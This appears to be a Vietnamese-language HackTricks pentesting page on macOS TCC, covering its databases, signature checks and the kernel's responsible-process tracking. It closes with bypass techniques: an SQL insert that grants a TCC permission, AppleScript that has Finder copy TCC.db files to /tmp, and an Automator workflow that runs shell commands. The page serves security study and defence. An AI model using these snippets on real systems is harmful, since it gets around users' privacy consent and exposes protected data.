# macOS TCC

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>**Thông tin cơ bản**

**TCC (Tính minh bạch, Sự đồng ý và Quyền kiểm soát)** là một giao thức bảo mật tập trung vào việc quản lý quyền của ứng dụng. Vai trò chính của giao thức này là bảo vệ các tính năng nhạy cảm như **dịch vụ định vị, danh bạ, ảnh, micrô, camera, trợ năng và quyền truy cập toàn bộ ổ đĩa**. Bằng cách yêu cầu người dùng đồng ý rõ ràng trước khi cấp cho ứng dụng quyền truy cập các thành phần này, TCC tăng cường quyền riêng tư và khả năng kiểm soát dữ liệu của người dùng.

Người dùng gặp TCC khi ứng dụng yêu cầu quyền truy cập các tính năng được bảo vệ. Yêu cầu này xuất hiện dưới dạng lời nhắc cho phép người dùng **chấp thuận hoặc từ chối quyền truy cập**. Ngoài ra, TCC cũng hỗ trợ các thao tác trực tiếp của người dùng, chẳng hạn như **kéo và thả tệp vào một ứng dụng**, để cấp quyền truy cập vào những tệp cụ thể, bảo đảm ứng dụng chỉ có quyền truy cập những gì được cho phép một cách rõ ràng.

![Ví dụ về lời nhắc TCC](https://rainforest.engineering/images/posts/macos-tcc/tcc-prompt.png?1620047855)

**TCC** được xử lý bởi **daemon** nằm tại `/System/Library/PrivateFrameworks/TCC.framework/Support/tccd` và được cấu hình trong `/System/Library/LaunchDaemons/com.apple.tccd.system.plist` (đăng ký dịch vụ mach `com.apple.tccd.system`).

Có một **tccd ở chế độ người dùng** chạy cho mỗi người dùng đã đăng nhập, được định nghĩa trong `/System/Library/LaunchAgents/com.apple.tccd.plist` và đăng ký các dịch vụ mach `com.apple.tccd` và `com.apple.usernotifications.delegate.com.apple.tccd`.

Ở đây, bạn có thể thấy tccd chạy với tư cách hệ thống và với tư cách người dùng:

```bash
ps -ef | grep tcc
    0   374     1   0 Thu07PM ??         2:01.66 /System/Library/PrivateFrameworks/TCC.framework/Support/tccd system
  501 63079     1   0  6:59PM ??         0:01.95 /System/Library/PrivateFrameworks/TCC.framework/Support/tccd
```

Quyền được **kế thừa từ ứng dụng mẹ** và các **quyền** được **theo dõi** dựa trên **Bundle ID** và **Developer ID**.

### <span class="translation-source-anchor" id="tcc-databases"></span>Cơ sở dữ liệu TCC

Các quyết định cho phép/từ chối sau đó được lưu trong một số cơ sở dữ liệu TCC:

- Cơ sở dữ liệu toàn hệ thống tại **`/Library/Application Support/com.apple.TCC/TCC.db`** .
  - Cơ sở dữ liệu này **được SIP bảo vệ**, nên chỉ khi vượt qua được SIP mới có thể ghi vào đó.
- Cơ sở dữ liệu TCC của người dùng **`$HOME/Library/Application Support/com.apple.TCC/TCC.db`** dành cho các tùy chọn riêng của từng người dùng.
  - Cơ sở dữ liệu này được bảo vệ để chỉ những tiến trình có đặc quyền TCC cao, chẳng hạn như Full Disk Access, mới có thể ghi vào đó (nhưng nó không được SIP bảo vệ).

> [!WARNING]
> Các cơ sở dữ liệu nêu trên cũng **được TCC bảo vệ đối với quyền đọc**. Vì vậy, bạn **sẽ không thể đọc** cơ sở dữ liệu TCC của người dùng thông thường của mình, trừ khi thao tác đọc được thực hiện từ một tiến trình có đặc quyền TCC.
>
> Tuy nhiên, hãy nhớ rằng một tiến trình có các đặc quyền cao này (như **FDA** hoặc **`kTCCServiceEndpointSecurityClient`**) sẽ có thể ghi vào cơ sở dữ liệu TCC của người dùng

- Có một cơ sở dữ liệu TCC **thứ ba** tại **`/var/db/locationd/clients.plist`** để chỉ ra những client được phép **truy cập dịch vụ vị trí**.
- **`/Library/Application Support/com.apple.TCC/REG.db`** ghi lại các đường dẫn cơ sở dữ liệu TCC đã đăng ký. Một cơ sở dữ liệu người dùng được đặt sẵn có thể bị từ chối nếu chưa được đăng ký; chỉ biết đường dẫn này không đồng nghĩa với việc có quyền truy cập vào một trong hai cơ sở dữ liệu.<sup>[[6]](#references)</sup>
- **`/Library/Application Support/com.apple.TCC/MDMOverrides.plist`** chứa các quyết định Privacy Preferences Policy Control (PPPC) được quản lý. Hãy kiểm tra tệp này khi một ứng dụng có quyền được cấp theo chính sách quản lý nhưng quyền đó không xuất hiện trong các hàng `access` thông thường.<sup>[[7]](#references)</sup>
- Tệp **`/Library/Apple/Library/Bundles/TCC_Compatibility.bundle/Contents/Resources/AllowApplicationsList.plist`** được SIP bảo vệ (nhưng bất kỳ ai cũng có thể đọc) là danh sách cho phép gồm các ứng dụng cần ngoại lệ TCC.

> [!TIP]
> Cơ sở dữ liệu TCC trong **iOS** nằm tại **`/private/var/mobile/Library/TCC/TCC.db`**

> [!TIP]
> **Giao diện trung tâm thông báo** có thể thực hiện **thay đổi trong cơ sở dữ liệu TCC của hệ thống**:
>
> ```bash
> codesign -dv --entitlements :- /System/Library/PrivateFrameworks/TCC.framework/> Support/tccd
> [..]
> com.apple.private.tcc.manager
> com.apple.rootless.storage.TCC
> ```
>
> Tuy nhiên, người dùng có thể **đặt lại các quy tắc** bằng tiện ích dòng lệnh **`tccutil`**; tiện ích này không có thao tác truy vấn nào được tài liệu hóa.<sup>[[4]](#references)</sup>

#### <span class="translation-source-anchor" id="query-the-databases"></span>Truy vấn các cơ sở dữ liệu

{{#tabs}}
{{#tab name="user DB"}}

```bash
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db
sqlite> .schema
# Tables: admin, policies, active_policy, access, access_overrides, expired, active_policy_id
# The table access contains the permissions per services
sqlite> select service, client, auth_value, auth_reason from access;
kTCCServiceLiverpool|com.apple.syncdefaultsd|2|4
kTCCServiceSystemPolicyDownloadsFolder|com.tinyspeck.slackmacgap|2|2
kTCCServiceMicrophone|us.zoom.xos|2|2
[...]

# Check user approved permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=2;
# Check user denied permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=0;
```

{{#endtab}}

{{#tab name="system DB"}}

```bash
sqlite3 /Library/Application\ Support/com.apple.TCC/TCC.db
sqlite> .schema
# Tables: admin, policies, active_policy, access, access_overrides, expired, active_policy_id
# The table access contains the permissions per services
sqlite> select service, client, auth_value, auth_reason from access;
kTCCServiceLiverpool|com.apple.syncdefaultsd|2|4
kTCCServiceSystemPolicyDownloadsFolder|com.tinyspeck.slackmacgap|2|2
kTCCServiceMicrophone|us.zoom.xos|2|2
[...]

# Get all FDA
sqlite> select service, client, auth_value, auth_reason from access where service = "kTCCServiceSystemPolicyAllFiles" and auth_value=2;

# Check user approved permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=2;
# Check user denied permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=0;
```

{{#endtab}}
{{#endtabs}}

> [!TIP]
> Bằng cách kiểm tra cả hai cơ sở dữ liệu, bạn có thể xác định những quyền mà một ứng dụng đã được cấp, đã bị từ chối hoặc chưa có (ứng dụng sẽ yêu cầu quyền đó).

- **`service`** là biểu diễn dạng chuỗi của **quyền** TCC
- **`client`** là **bundle ID** hoặc **đường dẫn đến tệp nhị phân** có các quyền đó
- **`client_type`** cho biết đó là Bundle Identifier (0) hay đường dẫn tuyệt đối (1)

<details>

<summary>Cách thực thi nếu đó là đường dẫn tuyệt đối</summary>

Chỉ cần thực hiện **`launctl load you_bin.plist`**, với một plist như sau:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <!-- Label for the job -->
    <key>Label</key>
    <string>com.example.yourbinary</string>

    <!-- The path to the executable -->
    <key>Program</key>
    <string>/path/to/binary</string>

    <!-- Arguments to pass to the executable (if any) -->
    <key>ProgramArguments</key>
    <array>
        <string>arg1</string>
        <string>arg2</string>
    </array>

    <!-- Run at load -->
    <key>RunAtLoad</key>
    <true/>

    <!-- Keep the job alive, restart if necessary -->
    <key>KeepAlive</key>
    <true/>

    <!-- Standard output and error paths (optional) -->
    <key>StandardOutPath</key>
    <string>/tmp/YourBinary.stdout</string>
    <key>StandardErrorPath</key>
    <string>/tmp/YourBinary.stderr</string>
</dict>
</plist>
```

</details>

- **`auth_value`** có thể có các giá trị khác nhau: denied(0), unknown(1), allowed(2) hoặc limited(3).
- **`auth_reason`** có thể nhận các giá trị sau: Error(1), User Consent(2), User Set(3), System Set(4), Service Policy(5), MDM Policy(6), Override Policy(7), Missing usage string(8), Prompt Timeout(9), Preflight Unknown(10), Entitled(11), App Type Policy(12)
- Trường **csreq** dùng để chỉ định cách xác minh tệp nhị phân sẽ được thực thi và cấp quyền TCC:

```bash
# Query to get cserq in printable hex
select service, client, hex(csreq) from access where auth_value=2;

# To decode it (https://stackoverflow.com/questions/52706542/how-to-get-csreq-of-macos-application-on-command-line):
BLOB="FADE0C000000003000000001000000060000000200000012636F6D2E6170706C652E5465726D696E616C000000000003"
echo "$BLOB" | xxd -r -p > terminal-csreq.bin
csreq -r- -t < terminal-csreq.bin

# To create a new one (https://stackoverflow.com/questions/52706542/how-to-get-csreq-of-macos-application-on-command-line):
REQ_STR=$(codesign -d -r- /Applications/Utilities/Terminal.app/ 2>&1 | awk -F ' => ' '/designated/{print $2}')
echo "$REQ_STR" | csreq -r- -b /tmp/csreq.bin
REQ_HEX=$(xxd -p /tmp/csreq.bin  | tr -d '\n')
echo "X'$REQ_HEX'"
```

- Để biết thêm thông tin về **các trường khác** của bảng, [**hãy xem bài viết blog này**](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive).<sup>[[1]](#references)</sup>

Bạn cũng có thể kiểm tra **các quyền đã được cấp** cho ứng dụng trong `System Preferences --> Security & Privacy --> Privacy --> Files and Folders`.

> [!TIP]
> Người dùng có thể **đặt lại** các quy tắc bằng **`tccutil`**, nhưng phải kiểm tra các cơ sở dữ liệu để tra cứu các quyền đã được cấp.<sup>[[4]](#references)</sup>

#### <span class="translation-source-anchor" id="reset-tcc-permissions"></span>Đặt lại quyền TCC

```bash
# You can reset all the permissions given to an application with
tccutil reset All app.some.id

# Reset the permissions granted to all apps
tccutil reset All
```

#### <span class="translation-source-anchor" id="identify-apple-events-sender-and-target-grants"></span>Xác định các quyền được cấp cho bên gửi và đích của Apple Events

Một quyền cấp Automation là quyết định **từ bên gửi đến đích**, không phải quyền điều khiển mọi ứng dụng. Khi có quyền truy cập cơ sở dữ liệu người dùng, hãy liệt kê các cặp bên gửi/đích được cho phép trước khi thử các quy trình làm việc [Apple Events](macos-apple-events.md) hoặc Finder bên dưới. `csreq` xác định bên gửi và `indirect_object_code_identity` xác định đích; hãy giải mã mọi blob khác null bằng phương pháp `csreq` ở trên.<sup>[[1]](#references)</sup>

```bash
sqlite3 "$HOME/Library/Application Support/com.apple.TCC/TCC.db" \
  "SELECT client, indirect_object_identifier AS target, \
          hex(csreq) AS sender_req, \
          hex(indirect_object_code_identity) AS target_req \
   FROM access WHERE service='kTCCServiceAppleEvents' AND auth_value=2;"
```

### <span class="translation-source-anchor" id="tcc-signature-checks"></span>Kiểm tra chữ ký TCC

**Cơ sở dữ liệu** TCC lưu **Bundle ID** của ứng dụng, đồng thời cũng **lưu** **thông tin** về **chữ ký** để **đảm bảo** rằng ứng dụng yêu cầu sử dụng một quyền là đúng ứng dụng đó.

```bash
# From sqlite
sqlite> select service, client, hex(csreq) from access where auth_value=2;
#Get csreq

# From bash
echo FADE0C00000000CC000000010000000600000007000000060000000F0000000E000000000000000A2A864886F763640601090000000000000000000600000006000000060000000F0000000E000000010000000A2A864886F763640602060000000000000000000E000000000000000A2A864886F7636406010D0000000000000000000B000000000000000A7375626A6563742E4F550000000000010000000A364E33385657533542580000000000020000001572752E6B656570636F6465722E54656C656772616D000000 | xxd -r -p - > /tmp/telegram_csreq.bin
## Get signature checks
csreq -t -r /tmp/telegram_csreq.bin
(anchor apple generic and certificate leaf[field.1.2.840.113635.100.6.1.9] /* exists */ or anchor apple generic and certificate 1[field.1.2.840.113635.100.6.2.6] /* exists */ and certificate leaf[field.1.2.840.113635.100.6.1.13] /* exists */ and certificate leaf[subject.OU] = "6N38VWS5BX") and identifier "ru.keepcoder.Telegram"
```

> [!WARNING]
> Vì vậy, các ứng dụng khác có cùng tên và bundle ID sẽ không thể sử dụng những quyền đã được cấp cho ứng dụng khác.

### <span class="translation-source-anchor" id="entitlements--tcc-permissions"></span>Entitlements & quyền TCC

Việc cấp quyền TCC không ghi đè các hạn chế của **App Sandbox**. Một ứng dụng camera chạy trong sandbox cần `com.apple.security.device.camera`; Apple cũng cung cấp khả năng này cho các ứng dụng dùng Hardened Runtime. Không entitlement nào trong hai loại này bỏ qua bước yêu cầu người dùng đồng ý riêng biệt. Đừng coi entitlement của sandbox là điều kiện tiên quyết bắt buộc đối với mọi tiến trình không chạy trong sandbox. Khi một yêu cầu thất bại, hãy kiểm tra cả entitlements của tệp thực thi lẫn ứng dụng chịu trách nhiệm.<sup>[[8]](#references)[[9]](#references)</sup>

Lưu ý rằng entitlements là các tệp plist và là một phần của chữ ký mã; chúng còn được băm trong chữ ký mã thông qua các slot đặc biệt và có thể được truy vấn trong kernel bằng mã kernel hoặc trong không gian người dùng bằng `csops(#169)` hoặc `csops_audittoken(#170)`.

Tuy nhiên, để ứng dụng **truy cập** **một số thư mục của người dùng**, chẳng hạn như `~/Desktop`, `~/Downloads` và `~/Documents`, chúng **không cần** có **entitlements cụ thể nào.** Hệ thống sẽ xử lý việc truy cập một cách minh bạch và **hỏi ý kiến người dùng** khi cần.

- [https://newosxbook.com/ent.php](https://newosxbook.com/ent.php)

Các ứng dụng của Apple **sẽ không tạo lời nhắc**. Chúng có **quyền được cấp sẵn** trong danh sách **entitlements** của mình, nghĩa là chúng **sẽ không bao giờ tạo cửa sổ bật lên**, **cũng không** xuất hiện trong bất kỳ **cơ sở dữ liệu TCC nào.** Ví dụ:

```bash
codesign -dv --entitlements :- /System/Applications/Calendar.app
[...]
<key>com.apple.private.tcc.allow</key>
<array>
    <string>kTCCServiceReminders</string>
    <string>kTCCServiceCalendar</string>
    <string>kTCCServiceAddressBook</string>
</array>
```

Điều này sẽ giúp Calendar không phải yêu cầu người dùng cấp quyền truy cập lời nhắc, lịch và sổ địa chỉ.

> [!TIP]
> Ngoài một số tài liệu chính thức về entitlements, bạn cũng có thể tìm thấy **thông tin không chính thức và thú vị về entitlements tại** [**https://newosxbook.com/ent.jl**](https://newosxbook.com/ent.jl)

Một số quyền TCC gồm: kTCCServiceAppleEvents, kTCCServiceCalendar, kTCCServicePhotos... Không có danh sách công khai nào định nghĩa tất cả các quyền này, nhưng bạn có thể xem [**danh sách các quyền đã biết**](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive#service).<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="sensitive-unprotected-places"></span>Những vị trí nhạy cảm không được bảo vệ

- $HOME (chính thư mục này)
- $HOME/.ssh, $HOME/.aws, v.v.
- /tmp

### <span class="translation-source-anchor" id="user-intent--comapplemacl"></span>Ý định của người dùng / com.apple.macl

Như đã đề cập trước đó, bạn có thể **cấp cho một ứng dụng quyền truy cập vào một tệp bằng cách kéo\&thả tệp vào ứng dụng đó**. Quyền truy cập này sẽ không được ghi trong bất kỳ cơ sở dữ liệu TCC nào mà nằm trong một **thuộc tính mở rộng** **của tệp**. Thuộc tính này sẽ **lưu UUID** của ứng dụng được cấp quyền:<sup>[[2]](#references)</sup>

```bash
xattr Desktop/private.txt
com.apple.macl

# Check extra access to the file
## Script from https://gist.githubusercontent.com/brunerd/8bbf9ba66b2a7787e1a6658816f3ad3b/raw/34cabe2751fb487dc7c3de544d1eb4be04701ac5/maclTrack.command
macl_read Desktop/private.txt
Filename,Header,App UUID
"Desktop/private.txt",0300,769FD8F1-90E0-3206-808C-A8947BEBD6C3

# Get the UUID of the app
otool -l /System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal| grep uuid
    uuid 769FD8F1-90E0-3206-808C-A8947BEBD6C3
```

> [!TIP]
> Điều đáng chú ý là thuộc tính **`com.apple.macl`** do **Sandbox** quản lý, chứ không phải tccd.
>
> Cũng lưu ý rằng nếu bạn chuyển một tệp cho phép UUID của một ứng dụng trên máy tính của mình sang một máy tính khác, quyền truy cập sẽ không được cấp cho ứng dụng đó, vì cùng một ứng dụng sẽ có UID khác nhau.

Thuộc tính mở rộng `com.apple.macl` **không thể bị xóa** như các thuộc tính mở rộng khác vì nó **được SIP bảo vệ**. Tuy nhiên, như [**được giải thích trong bài viết này**](https://www.brunerd.com/blog/2020/01/07/track-and-tackle-com-apple-macl/), bạn có thể vô hiệu hóa thuộc tính đó bằng cách **nén tệp thành ZIP**, **xóa** tệp rồi **giải nén** tệp.<sup>[[3]](#references)</sup>






## <span class="translation-source-anchor" id="xnu-responsible-process-mechanism"></span>Cơ chế tiến trình chịu trách nhiệm của XNU

Trong macOS/iOS, cơ chế **tiến trình chịu trách nhiệm** là một tính năng bảo mật quan trọng được framework **TCC (Minh bạch, Đồng ý và Kiểm soát)** và các hệ thống bảo mật khác sử dụng để theo dõi tiến trình nào chịu trách nhiệm sau cùng cho một hành động, ngay cả khi hành động đó đi qua một chuỗi tiến trình con.

Khi TCC kiểm tra quyền (ví dụ: camera, micrô, vị trí), nó không phải lúc nào cũng kiểm tra tiến trình trực tiếp đưa ra yêu cầu. Thay vào đó, nó kiểm tra **tiến trình chịu trách nhiệm** — thường là ứng dụng GUI đã khởi tạo hành động, ngay cả khi yêu cầu thực tế đến từ một tiến trình trợ giúp hoặc daemon.

Để xác định ứng dụng thực sự được quy trách nhiệm cho một yêu cầu, hãy theo dõi luồng thông báo `AttributionChain` của TCC trong khi kích hoạt thao tác được bảo vệ. Cách này đáng tin cậy hơn việc cấp quyền cho tệp thực thi trợ giúp chỉ vì nó đã thực hiện lệnh gọi API. Hãy so sánh danh tính được báo cáo với bundle ID hoặc đường dẫn và yêu cầu về chữ ký trong hàng `access` tương ứng.<sup>[[10]](#references)</sup>

```bash
log stream --debug --predicate 'subsystem == "com.apple.TCC" AND eventMessage BEGINSWITH "AttributionChain"'
```

<details>
<summary>Cách xác định Responsible Process</summary>

### <span class="translation-source-anchor" id="process-structure-fields"></span>Các trường trong cấu trúc tiến trình

Mỗi tiến trình trong XNU duy trì hai mã định danh UUID quan trọng:

```c
// From bsd/sys/proc_internal.h
struct proc {
    // ...
    pid_t   p_responsible_pid;          // PID of the responsible process
    uint8_t p_uuid[16];                 // UUID from LC_UUID load command (self)
    uint8_t p_responsible_uuid[16];     // UUID of pid responsible for this process
    // ...
};
```

- **`p_uuid`**: UUID của chính tiến trình (lấy từ lệnh nạp `LC_UUID` trong tệp nhị phân Mach-O của tiến trình)
- **`p_responsible_pid`**: PID của tiến trình chịu trách nhiệm
- **`p_responsible_uuid`**: UUID của tiến trình chịu trách nhiệm (vẫn được giữ lại ngay cả sau khi tiến trình đó thoát)

### <span class="translation-source-anchor" id="how-responsible-process-is-set"></span>Cách thiết lập tiến trình chịu trách nhiệm

1. **Trong khi tạo tiến trình (Fork)**

Khi một tiến trình mới được tạo thông qua `fork()` hoặc `posix_spawn()`, tiến trình chịu trách nhiệm được kế thừa từ tiến trình cha (syscall `exec()` tái sử dụng cấu trúc `proc` hiện có, vì vậy bước này không được lặp lại ở đó):

**Vị trí**: `bsd/kern/kern_fork.c:1053`

```c
// In fork1_internal() - called during all process creation
proc_set_responsible_pid(child_proc, parent_proc->p_responsible_pid);
```

**Các điểm chính:**
- Các tiến trình con **kế thừa** `p_responsible_pid` từ tiến trình cha
- Điều này tạo ra một **chuỗi trách nhiệm** xuyên suốt hệ thống phân cấp tiến trình
- Tiến trình chịu trách nhiệm thường trỏ đến ứng dụng GUI ban đầu

2. **Hàm cốt lõi: `proc_set_responsible_pid()`**

**Vị trí**: `bsd/kern/kern_proc.c:4817-4831`

```c
void
proc_set_responsible_pid(proc_t target_proc, pid_t responsible_pid)
{
    target_proc->p_responsible_pid = responsible_pid;
    
    if (responsible_pid >= 0) {
        proc_t responsible_proc = proc_find(responsible_pid);
        if (responsible_proc != PROC_NULL) {
            // Copy the responsible process's UUID for persistent identification
            proc_getexecutableuuid(responsible_proc, 
                target_proc->p_responsible_uuid, 
                sizeof(target_proc->p_responsible_uuid));
            proc_rele(responsible_proc);
        }
    }
    return;
}
```

**Chức năng này thực hiện những gì:**
1. **Đặt PID của tiến trình chịu trách nhiệm** trong tiến trình đích
2. **Tra cứu tiến trình chịu trách nhiệm** bằng `proc_find()` (tăng số lượng tham chiếu)
3. **Sao chép UUID** từ `p_uuid` của tiến trình chịu trách nhiệm sang `p_responsible_uuid` của tiến trình đích
4. **Giải phóng tham chiếu** bằng `proc_rele()` (giảm số lượng tham chiếu)

3. **Tại sao lưu cả PID và UUID?**

Cách lưu trữ cả hai giải quyết một vấn đề nghiêm trọng:

| Trường | Mục đích | Vấn đề | Giải pháp |
|-------|---------|---------|----------|
| `p_responsible_pid` | Tra cứu nhanh tiến trình hiện tại | PID có thể được tái sử dụng sau khi tiến trình kết thúc | Dùng để tra cứu tiến trình đang hoạt động |
| `p_responsible_uuid` | Định danh lâu dài | Vẫn tồn tại sau khi tiến trình kết thúc | Dùng để kiểm tra bảo mật và kiểm toán |

**Vấn đề**: Nếu tiến trình chịu trách nhiệm kết thúc trước tiến trình con, PID có thể được tái sử dụng và gán cho một tiến trình hoàn toàn khác.

**Giải pháp**: UUID là bất biến và xác định duy nhất tệp nhị phân cụ thể đã chịu trách nhiệm, ngay cả sau khi tiến trình đó kết thúc.

### <span class="translation-source-anchor" id="process-creation-flow"></span>Luồng tạo tiến trình

```
┌─────────────────────────────────────────────────────────────┐
│ Parent Process (e.g., Safari)                               │
│ p_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81              │
│ p_responsible_pid: 1234 (points to itself)                 │
│ p_responsible_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81  │
└─────────────────────┬───────────────────────────────────────┘
                      │
                      │ fork() / posix_spawn()
                      ▼
         ┌────────────────────────────┐
         │ kern_fork.c:fork1_internal │
         │                            │
         │ proc_set_responsible_pid(  │
         │   child_proc,              │
         │   parent->p_responsible_pid│
         │ );                         │
         └────────────┬───────────────┘
                      │
                      ▼
         ┌────────────────────────────┐
         │ proc_set_responsible_pid() │
         │                            │
         │ 1. Set p_responsible_pid   │
         │ 2. Find responsible proc   │
         │ 3. Copy UUID               │
         │ 4. Release reference       │
         └────────────┬───────────────┘
                      │
                      ▼
┌─────────────────────────────────────────────────────────────┐
│ Child Process (e.g., SafariHelper)                          │
│ p_uuid: B266C9DD-8E3F-4AAA-9F1E-71D2E3CDEF82              │
│ p_responsible_pid: 1234 (inherited from parent)            │
│ p_responsible_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81  │
│                     (copied from Safari)                    │
└─────────────────────────────────────────────────────────────┘
```

### <span class="translation-source-anchor" id="uuid-source-lc_uuid-load-command"></span>Nguồn UUID: Lệnh nạp LC_UUID

UUID được lưu trong `p_uuid` lấy từ **lệnh nạp `LC_UUID` của tệp thực thi Mach-O**:

1. **Thời điểm biên dịch**

```bash
# When linking, the linker (ld) generates a unique UUID
$ ld -o myapp myapp.o
# Embedded in the Mach-O binary as LC_UUID load command
```

2. **Thời điểm thực thi**

**Vị trí**: `bsd/kern/mach_loader.c:2393-2413`

```c
static load_return_t
load_uuid(struct uuid_command *uulp, char *command_end, load_result_t *result)
{
    if ((uulp->cmdsize < sizeof(struct uuid_command)) ||
        (((char *)uulp + sizeof(struct uuid_command)) > command_end)) {
        return LOAD_BADMACHO;
    }

    // Extract UUID from LC_UUID load command
    memcpy(&result->uuid[0], &uulp->uuid[0], sizeof(result->uuid));
    return LOAD_SUCCESS;
}
```

3. **Được lưu trong cấu trúc tiến trình**

**Vị trí**: `bsd/kern/kern_exec.c:2281`

```c
// After loading the Mach-O binary during exec()
proc_setexecutableuuid(p, &load_result.uuid[0]);
```

**Vị trí**: `bsd/kern/kern_proc.c:1912-1915`

```c
void
proc_setexecutableuuid(proc_t p, const unsigned char *uuid)
{
    memcpy(p->p_uuid, uuid, sizeof(p->p_uuid));
}
```
</details>


## <span class="translation-source-anchor" id="tcc-privesc--bypasses"></span>Leo thang đặc quyền & Vượt qua TCC

### <span class="translation-source-anchor" id="insert-into-tcc"></span>Chèn vào TCC

Nếu có lúc bạn giành được quyền ghi vào cơ sở dữ liệu TCC, bạn có thể dùng lệnh tương tự như sau để thêm một mục (xóa các chú thích):

<details>

<summary>Ví dụ về cách chèn vào TCC</summary>

```sql
INSERT INTO access (
    service,
    client,
    client_type,
    auth_value,
    auth_reason,
    auth_version,
    csreq,
    policy_id,
    indirect_object_identifier_type,
    indirect_object_identifier,
    indirect_object_code_identity,
    flags,
    last_modified,
    pid,
    pid_version,
    boot_uuid,
    last_reminded
) VALUES (
    'kTCCServiceSystemPolicyDesktopFolder', -- service
    'com.googlecode.iterm2', -- client
    0, -- client_type (0 - bundle id)
    2, -- auth_value  (2 - allowed)
    3, -- auth_reason (3 - "User Set")
    1, -- auth_version (always 1)
    X'FADE0C00000000C40000000100000006000000060000000F0000000200000015636F6D2E676F6F676C65636F64652E697465726D32000000000000070000000E000000000000000A2A864886F7636406010900000000000000000006000000060000000E000000010000000A2A864886F763640602060000000000000000000E000000000000000A2A864886F7636406010D0000000000000000000B000000000000000A7375626A6563742E4F550000000000010000000A483756375859565137440000', -- csreq is a BLOB, set to NULL for now
    NULL, -- policy_id
    NULL, -- indirect_object_identifier_type
    'UNUSED', -- indirect_object_identifier - default value
    NULL, -- indirect_object_code_identity
    0, -- flags
    strftime('%s', 'now'), -- last_modified with default current timestamp
    NULL, -- assuming pid is an integer and optional
    NULL, -- assuming pid_version is an integer and optional
    'UNUSED', -- default value for boot_uuid
    strftime('%s', 'now') -- last_reminded with default current timestamp
);
```

</details>

### <span class="translation-source-anchor" id="tcc-payloads"></span>Payload TCC

Nếu đã vào được một ứng dụng có một số quyền TCC, hãy xem trang sau để tìm các payload TCC có thể dùng để khai thác những quyền đó:


{{#ref}}
macos-tcc-payloads.md
{{#endref}}

### Apple Events

Tìm hiểu về Apple Events tại:


{{#ref}}
macos-apple-events.md
{{#endref}}

### <span class="translation-source-anchor" id="automation-finder-to-fda"></span>Automation (Finder) để có FDA\*

Tên TCC của quyền Automation là: **`kTCCServiceAppleEvents`**\
Quyền TCC cụ thể này cũng chỉ rõ **ứng dụng có thể được điều khiển** trong cơ sở dữ liệu TCC (vì vậy, quyền này không cho phép điều khiển mọi thứ).

**Finder** là một ứng dụng **luôn có FDA** (ngay cả khi nó không xuất hiện trong giao diện người dùng), vì vậy nếu bạn có quyền **Automation** đối với ứng dụng này, bạn có thể khai thác các quyền của nó để **khiến nó thực hiện một số hành động**.\
Trong trường hợp này, ứng dụng của bạn sẽ cần quyền **`kTCCServiceAppleEvents`** đối với **`com.apple.Finder`**.<sup>[[4]](#references)</sup>

{{#tabs}}
{{#tab name="Steal users TCC.db"}}

```applescript
# This AppleScript will copy the system TCC database into /tmp
osascript<<EOD
tell application "Finder"
    set homeFolder to path to home folder as string
    set sourceFile to (homeFolder & "Library:Application Support:com.apple.TCC:TCC.db") as alias
    set targetFolder to POSIX file "/tmp" as alias
    duplicate file sourceFile to targetFolder with replacing
end tell
EOD
```

{{#endtab}}

{{#tab name="Steal systems TCC.db"}}

```applescript
osascript<<EOD
tell application "Finder"
    set sourceFile to POSIX file "/Library/Application Support/com.apple.TCC/TCC.db" as alias
    set targetFolder to POSIX file "/tmp" as alias
    duplicate file sourceFile to targetFolder with replacing
end tell
EOD
```

{{#endtab}}
{{#endtabs}}

Một biến thể ghi đã được báo cáo, khi có đường dẫn Automation đến Finder, là yêu cầu Finder **đổi tên thư mục `com.apple.TCC` của người dùng**. Sau đó, cơ sở dữ liệu nằm dưới đường dẫn đã đổi tên được sao chép sang một thư mục tạm, chỉnh sửa tại đó, sao chép trở lại, rồi khôi phục tên thư mục. Hàng `kTCCServiceAppleEvents` mới phải xác định **cả** tệp nhị phân gửi yêu cầu lẫn Finder, bao gồm các yêu cầu về mã của chúng; cấp quyền cho bên gửi mà không xác định danh tính của ứng dụng đích thì không tương đương. Kỹ thuật này phụ thuộc vào đường dẫn, vì vậy hãy kiểm chứng trên phiên bản macOS đích thay vì cho rằng chỉ riêng quyền Automation đối với Finder đã cho phép ghi tùy ý vào cơ sở dữ liệu.<sup>[[11]](#references)</sup>

> [!WARNING]
> Với quyền này, bạn có thể **yêu cầu Finder truy cập các thư mục bị TCC hạn chế** và cung cấp các tệp cho bạn, nhưng theo tôi biết, bạn **không thể khiến Finder thực thi mã tùy ý** để khai thác đầy đủ quyền truy cập FDA của Finder.
>
> Vì vậy, bạn sẽ không thể khai thác toàn bộ khả năng của FDA.

Đây là lời nhắc TCC để nhận quyền Automation đối với Finder:

<figure><img src="../../../../images/image (27).png" alt="" width="244"><figcaption></figcaption></figure>

> [!CAUTION]
> Lưu ý rằng vì ứng dụng **Automator** có quyền TCC **`kTCCServiceAppleEvents`**, ứng dụng này có thể **điều khiển bất kỳ ứng dụng nào**, chẳng hạn như Finder. Vì vậy, nếu có quyền điều khiển Automator, bạn cũng có thể điều khiển **Finder** bằng đoạn mã như bên dưới:

<details>

<summary>Mở một shell bên trong Automator</summary>

```applescript
osascript<<EOD
set theScript to "touch /tmp/something"

tell application "Automator"
   set actionID to Automator action id "com.apple.RunShellScript"
   tell (make new workflow)
      add actionID to it
      tell last Automator action
         set value of setting "inputMethod" to 1
         set value of setting "COMMAND_STRING" to theScript
      end tell
      execute it
   end tell
   activate
end tell
EOD
# Once inside the shell you can use the previous code to make Finder copy the TCC databases for example and not TCC prompt will appear
```

</details>

